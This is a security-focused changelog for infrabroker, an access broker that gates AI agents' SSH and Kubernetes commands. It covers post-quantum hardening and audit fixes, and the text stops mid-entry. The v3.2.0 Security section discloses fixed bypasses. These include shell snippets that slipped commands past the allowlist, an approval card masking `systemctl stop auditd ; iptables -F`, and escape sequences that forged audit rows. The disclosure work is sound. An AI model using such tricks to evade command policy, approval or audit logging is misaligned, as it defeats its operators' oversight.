# Changelog

## [v3.3.0] - 2026-12-06

Post-quantum hardening (#862): the internal TLS links now require an ML-KEM
hybrid key exchange, the key exchange negotiated over SSH, towards Kubernetes
and by each TLS caller is audited or reported and can be enforced
(`require_pq_kex`, `require_pq_tls`), and two long-lived signatures gain an
opt-in hybrid Ed25519 + ML-DSA form: sealed-exec envelopes (v2) and audit-log
checkpoints. Every new setting is off by default. Also new: the
single-instance posture is enforced with a file lock.

**Upgrade notes.** Two defaults change:

- **One process per audit log (#859, #860).** A second signer, control plane
  or broker on the same `audit_log` / `state_db` now refuses to start. A
  redeploy that starts the new process before the old one has stopped fails
  until the old one is gone, and two stdio MCP clients or sessions on the same
  config leave the second without the infrabroker tools: give each its own
  `audit_log`.
- **Internal TLS clients offer only the ML-KEM hybrids (#865).** A link from
  the broker, the control plane, `broker-ctl` or `approval-bridge` to the
  signer that crosses a proxy with an older TLS stack, or runs under
  `GODEBUG=tlsmlkem=0`, now fails the handshake.

Order of upgrade: the broker and the control plane must be at least as new as
the signer before `require_pq_kex` takes effect. For sealed-exec v2, upgrade
the host's shim first, then pin the pair, set `envelope_version: 2`, wait 5
minutes and run `install-shim.sh --require-v2`. Ship and retain the new
`*.checkpoints` sidecars with the audit log segments.

Exercised against real OpenSSH 10.0 / 9.2 servers and Kubernetes 1.35 / 1.30
API servers, directly and through the control plane (relayed `require_pq_kex`
for hosts and clusters, sealed-exec v2, human approval, `require_pq_tls`). Not
exercised end to end: `serve-mcp-http` with OIDC, and bastion hops.

### Added
- **Sealed-exec envelope v2 with a hybrid Ed25519 + ML-DSA-44 signature
  (#867)** — a v2 envelope is signed by the envelope's Ed25519 key and by a new
  ML-DSA-44 key (`envelope_mldsa_key`, a 32-byte seed) over the same bytes,
  under the new domain prefix `infrabroker-sealed-exec-v2`, and
  `infrabroker-shim` runs it only if both signatures verify against the two
  halves of one pinned pair. The pinned-key file gains a pair line
  (`mldsa44-ed25519 <base64>`, both public keys as one token, so halves of
  different pinned keys cannot be combined) and a `min-version 2` directive.
  A bare v1 line verifies v1 only and a pair verifies v2 only. The format is
  chosen per host on the signer with `"envelope_version": 2`, and the default
  stays v1. v1 envelopes are byte-for-byte unchanged. `install-shim.sh --check`
  warns, without failing, while a host still accepts v1, because that is what
  a downgrade needs. `--require-v2` removes the v1 keys and writes
  `min-version 2`, and `--allow-v1` undoes it.
  `broker-ctl envelope pubkey --mldsa-seed` prints the pair. The ML-DSA code
  is standard library only (`crypto/mldsa`), behind a small `internal/pqsig`
  package meant to be shared with the audit checkpoints (#866). The signer now
  also refuses, at the preflight, a command whose envelope would exceed
  131,050 bytes (Linux's limit on `$SSH_ORIGINAL_COMMAND`); before, it failed at
  the host. Plain commands up to the broker's 64 KiB cap fit in both formats.
  **Upgrade note:** nothing changes until you opt in. Existing hosts keep
  working after a shim upgrade with no config change. To migrate a host,
  upgrade its shim **first**, because an older shim refuses v2 envelopes and
  fails closed on a pair line. Then pin the pair, set `envelope_version 2` on
  the signer, wait 5 minutes and run `--require-v2` (docs/OPERATIONS.md § 2.2).
- **Post-quantum checkpoints for the audit logs (#866)** — every audit record
  is Ed25519-signed and SHA-256-chained, which a future quantum forger of
  Ed25519 could rewrite and re-sign. A new opt-in `audit_pq_key` (a 32-byte
  ML-DSA-65 seed, in `signer.json`, the broker's `config.json` and the control
  plane config) makes each service write hybrid checkpoints to
  `<audit_log>.checkpoints`: the chain head (`seq` and the hash of that
  record's line) and the checkpoint period, signed with both the Ed25519 audit
  key and ML-DSA-65, valid only if both verify. They are written at startup,
  every `audit_checkpoint_entries` records (default 1000), at the end of every
  `audit_checkpoint_seconds` period (default 900) in which records arrived,
  even if the log then goes quiet, before a rotation (the sidecar moves with
  its segment) and on a clean shutdown. The
  log lines are unchanged, so existing logs and older `broker-ctl` versions
  keep verifying. `broker-ctl audit verify --pq-key <seed>` (with `--key`)
  checks them and reports the last post-quantum protected `seq` and how many
  newer records rest on Ed25519 alone; it fails when a covered record was
  rewritten, when checkpoints are missing where the writer promised one, when
  the log has none at all, or when records follow the newest checkpoint
  although its signed time plus its period plus a 2-minute grace has passed
  (#884): removed checkpoints, a service that stopped uncleanly and has not
  restarted, or failing checkpoint writes. A copy of a live log taken earlier
  legitimately ends in such a tail; verify it with `--accept-stale-tail`.
  What stays undetected is a rewrite of the last `audit_checkpoint_seconds` +
  2 minutes of activity, and a consistent truncation of the log and its
  sidecar back to a checkpoint, which is only visible against the off-host
  copy. Without the key nothing changes and each
  service logs once that its audit log is Ed25519-only. `infrabroker init`
  now generates `pki/signer_audit_pq.seed` and `pki/audit_pq.seed` and sets
  them. A failed checkpoint write never fails the audited action; it is
  counted in `audit_checkpoint_failures_total`. Ship and retain the
  `*.checkpoints` sidecars with the log segments. Uses only Go's
  `crypto/mldsa`, through `internal/pqsig`, which now serves both parameter
  sets: ML-DSA-44 for sealed-exec envelopes, ML-DSA-65 for the audit
  checkpoints.
- **TLS servers report classical key exchanges per caller, and can require the
  post-quantum hybrids (#878)** — the signer, control plane, `serve-http` and
  `serve-mcp-http` accept classical TLS key exchanges on purpose, but nothing
  said which callers still used one. Each server now logs a warning the first
  time a caller identity (client certificate CN, or the OIDC subject on
  `serve-mcp-http`) negotiates a classical key exchange, once per identity per
  process and for at most 1024 identities (then a single overflow notice), so
  an unauthenticated flood cannot grow the memory or the log. Callers on a
  hybrid are never logged. It is a log line, not an audit record. A new
  top-level `require_pq_tls` setting (off by default; in `signer.json`, the
  control plane config and the broker's `config.json`, where it covers both
  HTTP frontends) restricts the server to the ML-KEM hybrids, so a client
  without one fails the handshake; the server refuses to start with it under
  `GODEBUG=tlsmlkem=0`. It is deliberately not named `require_pq_kex`, which is
  already the per-host SSH setting. Default behaviour is unchanged.
- **Post-quantum TLS to Kubernetes: audited per call, and enforceable per
  cluster (#877)** — the broker and the signer called the API server with Go's
  TLS defaults, so against an API server built with Go < 1.24 (Kubernetes <
  1.33), or a load balancer that terminates TLS without the hybrid or only
  speaks TLS 1.2, the bound token, the minter token and the request and
  response bodies travelled over a classical key exchange without saying so.
  The broker's k8s `executed` records and the signer's k8s `issued` records
  now carry `tls_kex`, the key exchange of the call (e.g. `X25519MLKEM768`, or
  `X25519 (TLS 1.2)`), so operators can find the clusters still exposed to
  record-now-decrypt-later. A new per-cluster `require_pq_kex` in
  `signer.json` (off by default) makes both offer only the ML-KEM hybrids over
  TLS 1.3 and fail the call at the handshake, before any token is sent, with
  an error naming the setting; under `GODEBUG=tlsmlkem=0` such a cluster fails
  every call. Without it nothing changes: clusters on TLS 1.2 keep working. It
  is sent to the broker in `/v1/clusters` and forwarded by the control plane,
  so both must be at least as new as the signer for the broker to enforce it.
- **Post-quantum SSH key exchange: audited per hop, and enforceable per host
  (#864)** — the broker already offered the hybrid `mlkem768x25519-sha256`
  first, but against an sshd without it (anything older than OpenSSH 9.9) it
  fell back to a classical key exchange without saying so. The `executed` and
  `session_open` records in the broker audit log now carry `ssh_kex`, the key
  exchange negotiated with each hop in chain order, so operators can find the
  hosts whose traffic is still exposed to record-now-decrypt-later. A new
  per-host `require_pq_kex` (in `signer.json`, or the broker's `config.json` in
  local mode; off by default) makes the broker offer only the hybrid and fail
  the connection instead of downgrading. It is sent to the broker in
  `/v1/hosts` and forwarded by the control plane, so both must be at least as
  new as the signer for it to take effect. Changing it invalidates the host's
  open sessions at their next command, like a route change. OPERATIONS.md
  covers enabling it and warns against pinning an
  `ssh-mldsa44-ed25519@openssh.com` host key, which the broker cannot parse.
- **The single-instance posture is now enforced on the host (#859, #860)** —
  the signer and the control plane were documented as single-instance, but
  nothing stopped a second process started against the same `state_db` and
  `audit_log` (a second unit, a manual run, a container overlapping its
  predecessor on the same volume). Both copies ran and silently split their
  state: a freeze applied through one was unknown to the other, so the kill
  switch failed open; an approval consumed on one could be issued again by the
  other; and both appended to one audit hash chain with independent sequence
  numbers. The same chain breakage hit two brokers on one audit log. The
  signer, the control plane and the broker now take an exclusive,
  non-blocking `flock` on a hidden sidecar next to their audit log, and the
  first two also next to their state db (`.audit.log.lock`,
  `.state.db.lock`). A second process exits at startup with an error that
  names the lock file and the holder's pid. Any locking error refuses startup
  (fail-closed). The kernel releases the lock when the process exits, crash
  included. **Upgrade note:** a redeploy that starts the new process before
  the old one has stopped, on the same files, now fails until the old one is
  gone. Instances on separate hosts with separate files are not detected;
  that remains the HA work in #293. **Stdio MCP:** each MCP client starts its
  own `infrabroker serve-mcp`, so two clients or sessions on the same config
  now leave the second without the infrabroker tools; give each a config with
  its own `audit_log` (the `audit_key` can be shared). See docs/HA.md,
  "Singleton assumptions".

### Changed
- **Internal TLS links require a post-quantum key exchange (#865)** — the
  TLS clients (broker, control plane → signer, `broker-ctl`,
  `approval-bridge`) now offer only the ML-KEM hybrids (`X25519MLKEM768`,
  `SecP256r1MLKEM768`, `SecP384r1MLKEM1024`). Until now every internal link
  negotiated one only because Go does so by default, and a server-side
  `CurvePreferences` change, `GODEBUG=tlsmlkem=0` or a proxy with an older TLS
  stack would have silently downgraded it. Such a link now fails the
  handshake instead. The servers are unchanged: they still prefer the hybrid
  and still accept classical third-party clients such as `curl` on
  OpenSSL < 3.5. Tests pin both halves.
- **`GODEBUG=tlsmlkem=0` is now reported instead of surfacing as a bare
  handshake error (#865)** — the setting removes the post-quantum key
  exchanges from Go's TLS defaults. The internal TLS clients (broker, control
  plane → signer, `broker-ctl`, `approval-bridge`) already failed closed under
  it, but only at the first request and with a generic handshake error; they
  now refuse to build their TLS configuration with an error naming the
  setting. The signer, control plane and broker HTTP servers still start (so
  third-party clients keep working) but log a warning that they will not
  negotiate a post-quantum key exchange. The check honours both the
  environment and any default compiled into the binary.

### Fixed
- **A command the broker accepts is no longer refused by the signer with an
  opaque `invalid request` (#885)** — the signer and the control plane capped the
  whole `/v1/sign` body at 64 KiB while the broker accepts a 64 KiB command, and
  the JSON encoder writes `<`, `>` and `&` as six bytes, so a command of 40,017
  bytes dense in `>/dev/null 2>&1 &&` was refused at the signer. Both now share
  one limit derived from the broker's input limit under worst-case escaping
  (448 KiB: 6 x 64 KiB of command plus 64 KiB for the other fields; a test ties
  it to `MaxInputLen`), and a larger body is answered `413` with a message that
  names the limit. The broker's signing client also stops HTML-escaping the
  request. `docs/OPERATIONS.md` § 2.2 "Command length" now gives, for v1 and v2
  separately, what works end to end. `serve-http`'s `POST /v1/ssh_run` still
  caps its own request body at 64 KiB with the bare `invalid request`; that
  section says so. The most one of these two mTLS endpoints
  now buffers per request is 448 KiB, up from 64 KiB.
- **`require_pq_tls` is no longer a silent no-op on a signer reload (#886)** —
  setting it in `signer.json` and sending `SIGHUP` logged a normal reload while
  the signer kept accepting classical TLS key exchanges. The signer now reads
  the requirement on every handshake: a reload (`SIGHUP`, `POST /v1/reload`,
  `auto_reload_seconds`, a policy mutation) turns it on or off for new
  connections, and a reload that turns it on under `GODEBUG=tlsmlkem=0` is
  refused with the previous config kept. Settings that are still read only at
  startup (`listen`, TLS material, `audit_log`, `audit_key`, `audit_pq_key`,
  `audit_checkpoint_*`, `audit_fail_mode`, `redact`, `state_db`,
  `monitor_listen`, `max_grant_ttl_seconds`, `auto_reload_seconds`) now produce
  a `reload: warning:` log line when the file differs from the running value,
  and `POST /v1/reload` returns them in a new `warnings` array, which
  `broker-ctl reload` prints. The control plane, `serve-http` and
  `serve-mcp-http` have no reload; their `require_pq_tls` is read at startup
  (docs/OPERATIONS.md § 3).
- **The release job no longer runs a floating privileged binfmt image (#836)** —
  `docker/setup-qemu-action` was pinned by commit, but its default input pulled
  `tonistiigi/binfmt:latest` and ran it privileged inside the job that holds
  `contents: write`, `packages: write` and the ghcr login, so every release
  trusted whatever that tag pointed to at push time. The step is gone: the
  image only copies the prebuilt per-arch binaries (no `RUN`), so the
  multi-arch build executes nothing foreign and never needed emulation.

### Documentation
- **What is and is not post-quantum (#869)** — THREAT_MODEL.md has a new gap
  (#15) for quantum adversaries. Key exchange in transit, the only threat that
  applies today (traffic recorded now, decrypted later), is covered on internal
  TLS and on SSH to hosts with OpenSSH 9.9 or later; TLS with third-party
  clients depends on their stack; nothing is encrypted at rest. Every signature
  is still classical unless opted in: the audit log is the long-lived one
  (hybrid checkpoints, #866), and a post-quantum SSH CA is blocked upstream. The summary table
  gains both rows, and OPERATIONS.md warns against `GODEBUG=tlsmlkem=0`.
- **Microsoft Entra ID as the OIDC issuer** — OPERATIONS §6 gains a verified recipe
  for running the HTTP frontend and the signer's `end_user_oidc` against Entra ID,
  for humans (MCP client, authorization code + PKCE) and agents (client_credentials)
  on the same frontend. It covers the objects to create (`az` commands), the config
  values and why each differs from the Keycloak defaults: v2 issuer, `aud` = the API
  app id rather than `resource_url`, `user_claim: "oid"`, a 5400 s token age, no
  `required_scopes` for app-only tokens, and group object ids in the hosts' `groups`.
  It also covers the MCP-client setup (no dynamic registration, explicit scope) and
  the failure and revocation behaviour.
- **`end_user_oidc.audience` must mirror the frontend's `oauth.audience`** — the
  `signer.example.json` and `end_user_oidc` field comments said it must equal the
  frontend's `resource_url`. That is the wrong value on IdPs whose `aud` is not the
  resource URL: on Entra ID it is the API app's client id. Following the old comment
  there made the signer reject every token.

### Internal
- **Toolchain to Go 1.27.4 (#863)** — `go` directive 1.26.11 -> 1.27.4
  (single-sourced into every workflow). Prerequisite for the ML-DSA work:
  `crypto/mldsa`, ML-DSA in `crypto/x509`/`crypto/tls` and
  `golang.org/x/crypto/ssh` ML-DSA (built only under `go1.27`; v0.58.0 already
  ships it, so no dependency bump was needed). No code changes; the TLS and
  SSH key-exchange tests that pin the post-quantum defaults pass unchanged.
- **SSH test certificates carry a principal** — the `internal/ssh` test
  helper signed a user certificate with no principals, which
  `golang.org/x/crypto` v0.59 now refuses to sign. Production signing already
  requires one; this unblocks the x/crypto bump.
- **`gorilla/websocket` bumped for GO-2026-6278** — the WebSocket client used
  by the Slack approval bridge (indirectly, through `slack-go` socketmode)
  generated frame mask keys with a weak PRNG. It is now pinned to upstream
  commit `d67f41855da4`, which uses `crypto/rand` (there is no tagged release
  with the fix; `slack-go` still requires v1.5.3). The bridge talks to Slack
  over TLS, so the practical exposure was low, but the finding failed the
  required `govulncheck` check on every pull request.
- **Dependency bumps** — `actions/setup-go` 7.0.0 -> 7.1.0 (#854) and
  `mkdocs-material` 9.8.1 -> 9.8.2 (#856).

## [v3.2.0] - 2026-11-18

Fifth security audit pass, shipped together with the four passes merged since
v3.1.3: the command-policy `shell_parse` walker becomes a fail-closed allowlist
(two policy bypasses closed), MCP-over-HTTP authorises every call with its own
token, root-run tooling no longer operates by path in service-owned
directories, and the audit log's integrity checks are tightened. Also new: the
`context_claim` attribution claim and the sandboxed-agent (ASP) guide.

### Security
- **`shell_parse` is a fail-closed allowlist of shell constructs (#820)** — the
  command-policy walker was a denylist of syntax nodes that vetted only the
  words of simple commands. A word anywhere else — a `for` list or loop
  variable, a `case` subject, a `[[ ]]` operand, a `let` / C-style-`for`
  expression, a `$((…))` outside a command's arguments — was never inspected,
  and real shells perform command substitution on text the parser models as an
  inert quoted string: `case $(( '$(cmd)' )) in *) <allowed command>;; esac`
  ran `cmd` on dash, bash, zsh and ksh while the policy saw only the allowed
  command. That bypassed allowlist, denylist and `require_approval` alike —
  including a fully anchored explicit-path allowlist — for any broker CN
  authorised on the host, and for the model behind it. The walker now accepts
  only simple commands joined by `|`, `&&`, `||`, `;`, numeric fd→fd
  redirects, `( )` / `{ }` groups and `if` / `while`; every other construct is
  rejected by default, including node types a future parser adds. Among simple
  commands, declaration builtins spelled as quoted words (`'export' A=1`),
  variable-writing builtins (`read`, `getopts`, `printf -v`, `unset`, …), zsh
  precommand modifiers (`noglob`, `repeat`, `emulate`, …) and builtins that
  arithmetic-evaluate an argument carrying substitution syntax
  (`test 'a[$(cmd)]' -eq 0`) are refused; that part is a verified blocklist,
  not a proof — the anchored explicit-path allowlist remains the control that
  holds. **Behaviour change:** `for` / `select` / `case` / `[[ ]]` / `let` /
  function declarations / `time` / `coproc` / `|&` / `{NAME}>&N` and the
  builtins above are now rejected on any host with an active command policy
  and `shell_parse` on; put such logic in a script on the host. **Upgrade the
  signer** — this is the fix that matters most in this release.
- **`shell_parse` refuses syntax that not every target shell reads the same
  way (#821)** — the policy parser reads the bash dialect and decoded ANSI-C
  `$'…'` strings, but a POSIX `/bin/sh` (dash) has no `$'…'`: in
  `echo $'\' ; cmd ; \'' #'` the policy saw one `echo` with one argument while
  dash — the sealed-exec shim's and the sudo wrapper's `/bin/sh -c`, and any
  account whose shell is `/bin/sh` on Debian/Ubuntu — ran `cmd`. `$'…'` and
  `$"…"` are now rejected (use plain quotes; this supersedes the #277 decode of
  `$'\x72\x6d'`), and a differential run of the accepted grammar against dash,
  bash 3.2/5.3 (also as `sh`), zsh and ksh93 closed the other divergences it
  found: `setopt` / `unsetopt` / `shopt` are refused and `set` accepts only the
  error-handling forms (`-e`, `-u`, `-o pipefail|errexit|nounset`); a command
  name ending in `:` (ksh label), starting with `!` (zsh `&!`) or containing
  `=` (zsh positional assignment), a command string starting with `-`/`+`, a
  NUL byte, a redirect without a command, a multi-digit fd, an unquoted `~`
  after `=` or `:` and a literal `$` followed by another character (zsh
  `$^x`/`$=x`/`$~x`/`$+x`) are rejected. **Behaviour change:** commands such as
  `sed "s/a$/b/" f`, `grep -E "a$|b$" f` or `tool --file=~/x` are now refused
  with the remedy in the message (single-quote the word); on a sudo host with
  no command policy a command using a refused form keeps the `/bin/sh -c`
  wrapper instead of the direct argv. The review covers those shells with
  default options — it is evidence, not a proof; the anchored explicit-path
  allowlist remains the control that holds.
- **Restrictive Kubernetes rules also cover collection lists (#800)** — a
  `deny` / `require_approval` rule pinned by `namespaces` or `names` never
  matched a `list`, whose canonical form carries `-` for "all namespaces" and
  for "no name": with a broad allow beside it, `k8s_list` across all namespaces
  (or of the namespace holding a pinned name) returned exactly the objects the
  rule restricted — `Secret` data included — and `list pods -/-` skipped the
  approval a `prod`-pinned rule demanded. A restrictive rule whose verbs cover
  `list` now also matches those collection reads (namespaced resources only for
  a namespace pin); allow rules and every other verb keep their exact meaning.
  **Behaviour change:** an all-namespaces list that could return an object such
  a rule restricts is now denied / approval-gated.
- **Kubernetes API client and minter never follow redirects (#801)** — a 3xx
  from whatever answers at `api_server` re-sent the bound token, the minter's
  standing token and, on 307/308, the `k8s_apply` manifest to the redirect
  target, including a plain `http://` URL on the same host (outside the pinned
  CA). Redirects now surface as an error that does not echo the target (k8s
  sibling of #453).
- **`self_approved` audit marker on the Kubernetes sign branch (#802)** — a
  `self_approve` caller approving its own `require_approval` k8s action was
  recorded as a bare `issued`, indistinguishable from a four-eyes approval; the
  marker the SSH branch writes (#118) now follows the k8s `issued` record too.
- **A hidden cluster is indistinguishable from an unknown one in `K8sExecute`
  (#803)** — the broker resolved the action against the cluster's resource
  table before any end-user group check, so a user `k8s_list_clusters` hides
  the cluster from could enumerate its `extra_resources` (CRD names, API
  groups) from the error text (broker-side sibling of #600).
- **MCP-over-HTTP authorises each tool call with that request's token
  (#807)** — the caller identity was read from the handler context, which on
  the stateful streamable transport is the `initialize` request's: groups, the
  attribution context and the forwarded raw token stayed frozen for the life of
  an `Mcp-Session-Id`, so a user removed from an IdP group kept its hosts until
  the broker restarted. The caller now comes from the current request only, and
  idle MCP sessions are closed after 30 minutes (a reaped session answers 404
  and the client re-initialises; live SSH sessions are owned by the caller id
  and survive).
- **PTY sessions disable history expansion (#808)** — on hosts whose `/bin/sh`
  is bash the interactive pty shell expanded `!`-events, so a printable line
  such as `!-1:s/echo //` was preflighted and audited verbatim while the host
  ran a different command (printable sibling of #642/#756).
- **Session lifetime is capped at the earliest hop certificate (#809)** — the
  cert-expiry cap (#124) used only the target certificate, so behind a bastion
  with a shorter `max_ttl_seconds` the session and its bastion connection
  outlived the bastion hop's own credential.
- **SSH handshakes are bounded by the timeout and the request context
  (#810)** — `ClientConfig.Timeout` only covers the TCP connect, so an endpoint
  that accepted TCP and never spoke blocked `ssh_execute` / `ssh_session_open`
  forever, leaking a goroutine, a socket and an ephemeral key per call. Every
  hop's handshake (direct and through a bastion) now fails within the bound and
  on cancellation.
- **Approval-poll transport failures are classified as upstream errors
  (#811)** — a failed `GET /v1/sign/result/<id>` returned the raw `*url.Error`,
  so the control-plane URL reached the model and the outage was audited as
  `denied` (#577/#753 sibling).
- **`broker-ctl audit repair` operates on descriptors and refuses links
  (#812)** — `--apply` wrote the quarantine file by path with a predictable
  name inside the service-owned log directory: a compromised service user that
  tore its own log's tail and pre-planted `<log>.corrupt-<timestamp>` symlinks
  got a root write of attacker-chosen bytes to any path when the operator ran
  the documented recovery (#679 class). The log is now opened once with
  `O_NOFOLLOW` (a symlinked, hard-linked or non-regular log is refused, also in
  dry-run), the quarantine is created `O_EXCL|O_NOFOLLOW` and synced before the
  log is truncated through the same descriptor, and an existing quarantine name
  is a hard error that changes nothing.
- **`broker-ctl` resolves a symlinked `--config` once per edit (#813)** — the
  #750 fix re-resolved the link at write time, so the owner of the service
  directory could flip it between the read and the write and have a root-run
  local edit replace any existing file with attacker-authored content. The path
  is now resolved before the first read, read without following links, and
  written to that same file; a symlink hop not owned by the user running
  `broker-ctl` is refused (**behaviour change:** `sudo broker-ctl --config
  <your-own-link>` must be given the real path).
- **A partial audit-log write is rolled back (#814)** — a short write
  (`ENOSPC`/`EDQUOT`) left a fragment the next successful Append was glued
  onto: a record returned as written — an issuance under fail-closed mode — was
  an unparseable line, `verify` failed permanently and `audit repair` refused.
  The file is truncated back to the start of the failed line; if that fails the
  next record starts on its own line.
- **`broker-ctl` text output escapes C1, bidi and other format controls
  (#815)** — the #748 escaping was byte-based and covered only C0 and DEL, so
  UTF-8-encoded C1 controls (U+009B CSI) and bidi overrides in an audited
  command still reached the operator's terminal; `approval list`,
  `revocations`, `policy grants` and echoed server error bodies are escaped
  too. `--json` output is unchanged.
- **`audit verify --key` requires canonical record bytes (#817)** — signatures
  were checked over the re-marshalled entry, so the newest record's raw bytes
  could be rewritten without the seed (an unknown member, an earlier duplicate
  key that first-wins parsers read, a re-spelled signature) and still verify,
  permanently after a restart. Each line must now be byte-identical to what
  Append writes.
- **Frozen-subject denials on discovery are audited within a budget (#828)** —
  `GET /v1/hosts` appended a signed `frozen_denied` record on every request
  from a frozen caller with no limit (and `GET /v1/clusters` audited none): the
  identity the kill switch targets could flood the audit log. Both endpoints
  still always answer 403, and audit at most `sign_rate_limit_per_min` denials
  per minute per frozen subject — a budget separate from the `/v1/sign` bucket,
  so a frozen broker behind a forwarder cannot drain the control plane's
  signing budget.
- **Webhook / Teams URL kept out of notifier errors (#831)** — a transport
  failure logged the full URL, whose path token or `sig=` query is the bearer
  secret for posting approval cards; errors now carry scheme and host only.
- **Operator recipes create signer-dir files as the service user (#832)** —
  the documented envelope-seed, k8s minter-token/CA and seed-rotation recipes
  had root write with `>` and `chown` by path inside the signer-writable state
  directory, where a compromised signer can plant a symlink (#679 sibling
  outside `install.sh`). They now use `sudo -u infrabroker-signer sh -c 'umask
  077 && … > file'`; the rotation seed is also readable by the signer now.
- **`install.sh` refuses a non-regular `<config>.example` and installs with
  `-T` (#835)** — a `signer.json.example` symlink to a directory planted in the
  signer-writable state dir made root drop a signer-owned file into that
  directory on every run.
- **Invalid UTF-8 is normalised before an audit entry is signed (#842)** — an
  entry whose free text carried invalid UTF-8 (an SSH error string relayed from
  a target host) was signed over bytes the verifier could not reproduce, so
  `audit verify --key` reported `signature invalid` for an intact record.
  Records already written that way stay unverifiable.
- **THREAT_MODEL states that audit-log tail truncation is not detectable
  (#816)** — the document claimed any deletion, including truncating the
  active file and restarting, was caught by `audit verify --all`; dropping the
  newest records or segments verifies clean (and since #279 so does
  truncate-and-restart). It is now listed as gap #14 with the off-host-copy
  mitigation; API.md, OPERATIONS.md and SECURITY.md are corrected to match.
- **Chat approval cards are deny-only when the command is masked or truncated
  (#829)** — the approval bridge showed the redacted command next to a live
  Approve button, and the requester chose the masked span: a
  `-----BEGIN … PRIVATE KEY-----` marker masked everything to the end of the
  string and the quoted alternatives of the password/token rules ran across
  `;`-separated stages, so `systemctl restart nginx ; echo -----BEGIN PRIVATE
  KEY----- ; systemctl stop auditd ; iptables -F` was presented as `systemctl
  restart nginx ; echo [REDACTED:private-key-block]` while the signer baked the
  full command into the certificate. A card whose command was masked (any
  masking, including an ordinary `--password=…`) or truncated now offers Deny
  only, with a pointer to the approval UI / `broker-ctl`, and the bridge
  refuses an Approve for any id whose card offered none. The default redaction
  patterns no longer cross shell stage separators (`;`, `|`, `&`, newline) and
  the private-key rule is fenced to PEM characters, so a planted trigger cannot
  mask later stages out of the audit log either.
- **Approver views escape Unicode format and control characters (#830)** — a
  command may carry bidi overrides/isolates (the signer rejects only CR/LF), and
  the approval web UI, the Slack and Teams cards and the log notifier rendered
  them raw, so a destructive stage could be displayed reordered as a trailing
  comment. Requester-controlled fields are now shown with Cf/C1 characters as
  visible `\u{XXXX}` escapes (presentation only); a Slack card whose escaped
  command no longer fits is deny-only.
- **`install-shim.sh --check` detects startup-file and `authorized_keys`
  routes around the sealed-exec shim (#833)** — the docs claimed `~/.bashrc` is
  never sourced for a force-command; bash does source it when started by sshd
  (`SSH_CLIENT` set on Debian/Ubuntu and Fedora/RHEL builds) and zsh always
  reads `~/.zshenv`, so an account-writable startup file defining an
  `infrabroker-shim` function replaced the verifier — envelope check, policy
  and approval — while `--check` reported all checks passed. The claims are
  corrected, a "Harden the sealed account" section recommends `/bin/sh` as the
  login shell (or root-owned home and startup files) and `AuthorizedKeysFile
  none`, and `--check --accounts` now FAILS on a startup file that mentions the
  shim and WARNS (advisory) on account-writable startup paths, a live
  `authorized_keys` or an sshd config that does not disable it.
- **`broker-ctl audit show` / `audit tail` / `policy recommend` escape control
  bytes in command text (#748)** — a recorded command is attacker-controlled
  and signed as-is: an agent only had to get a command containing
  `"\n<fake row>\n"` or a terminal escape *denied*, and `audit verify --key`
  (correctly) accepted the entry while the text renderers printed the bytes
  raw, so a forged row lined up with the real tabwriter columns and a fake
  `[PROMOTE] <host> ^.*$` block was indistinguishable from a real suggestion.
  Every free-text field now goes through `escapeText` (`\n` `\r` `\t` as
  two-character escapes, other C0 bytes and DEL as `\xNN`, printable text and
  UTF-8 untouched, no surrounding quotes); `--json` outputs are unchanged.
- **Audit-log shipper recipe no longer runs Vector as the service user
  (#732)** — OPERATIONS and `deploy/vector.example.toml` listed
  `User=infrabroker-signer` first; that user owns `/var/lib/infrabroker/signer`
  and is in the `infrabroker` group, so a shipper under it read the signer's
  mTLS key and audit seed (and a `pem` CA key) and could write `signer.json`
  and `state.db`. Root + `BindReadOnlyPaths=` is now the recipe, the
  service-user drop-in is called out as the exposure the per-service layout
  exists to prevent, and THREAT_MODEL's actors table gains a "Log shipper —
  untrusted reader" row.
- **`install.sh` state-dir re-own is scoped to single-link inodes (#733)** —
  the "upgrade from the single-user layout" step ran an unconditional
  `chown -R` over every service state directory on every run; #679 closed
  the symlink vector, but a hard link planted by a compromised service
  (`fs.protected_hardlinks=0`) was re-owned to it on the next upgrade. The
  re-own is now a `find` over directories and single-link entries not yet
  owned by the service user, `chown -h`'ed, and the `signer.json` chmod adds
  `-links 1`.
- **Docs toolchain installed from a hashed pip-compile lock (#736)** —
  `requirements-docs.txt` pinned `mkdocs-material` only and `docs.yml` ran a
  plain `pip install -r`, so ~28 transitive packages resolved unhashed into
  the job that builds the published Pages site. `requirements-docs.in` holds
  the top-level pin, `requirements-docs.txt` is the `--generate-hashes` lock,
  and `docs.yml` installs it with `--require-hashes`.
- **`GET /v1/sign/result/{id}` audits a denied/expired approval once, not on
  every poll (#746)** — the route makes no signer call and runs outside every
  rate limiter, so the originating broker CN could append one signed, fsynced
  `approval-denied` / `approval-timeout` record per poll for up to 2×TTL per
  approval. `Registry.ReportResultOnce` marks the terminal outcome reported;
  later polls answer 403/408 unaudited.
- **`OpenSession` wraps a signing failure as `ErrUpstream` (#753)** — the
  session-open signing path returned the raw signer error while `Execute`
  and the preflights wrap it, so an unreachable or 5xx signer leaked its
  internal URL to the model through `ssh_session_open` (#545/#577 sibling).
- **`broker-ctl host add --force` keeps the pinned `host_key` and warns when a
  key changes (#638)** — every `host add` used to require `--host-key` or
  `--scan` and wrote whatever key it got without saying anything. That made the
  documented update idiom (`--scan --force`) re-pin whatever answered on the
  network on every `--groups`/`--allow` edit, and a changed key (the one sign of
  a rebuilt or hijacked host) went unnoticed. A `--force` update of an existing
  host may now omit both flags, and the pin is kept. A supplied key that differs
  from the pin prints `warning: host key for "<name>" CHANGED (was <fp>, now
  <fp>)` to stderr, with an ssh-keyscan note when `--scan` was used. The write
  still goes through, because operators do rotate keys. The OPERATIONS examples
  no longer pass `--scan` for updates.
- **Confcheck duplicate-key rejection is now case-insensitive (#661)** —
  encoding/json matches object keys case-insensitively (last wins) and
  `DisallowUnknownFields` accepts the variant spelling, while a hujson `Patch`
  rewrites the exact-name member, so
  `{"sign_callers":["a"],"Sign_Callers":["b"]}` reproduced the #216 silent
  divergence (runtime enforced one value, patches edited the other).
  `checkDupKeys` now lowercases member names and fails closed on any
  case-variant duplicate, naming both spellings and the location; `Standardize`,
  `Strict` and `Patch` all inherit it.
- **k8s sign no longer leaks cluster-name existence to group-excluded callers
  (#672)** — `handleSignK8s` answered `unknown cluster` before the per-caller
  group gate, so a group-restricted caller could tell a non-existent cluster
  from one outside its groups (the SSH path applies `HostSetForCaller` first).
  The group gate now runs first: a restricted caller gets the same
  audited-denied 403 `cluster not authorised` for both; only unrestricted
  callers still get `unknown cluster`.
- **`install.sh` no longer follows a symlink planted in the signer-owned state
  dir (#679)** — the signer's config lives in `/var/lib/infrabroker/signer`,
  which the signer user can write. On a re-run the root installer ran
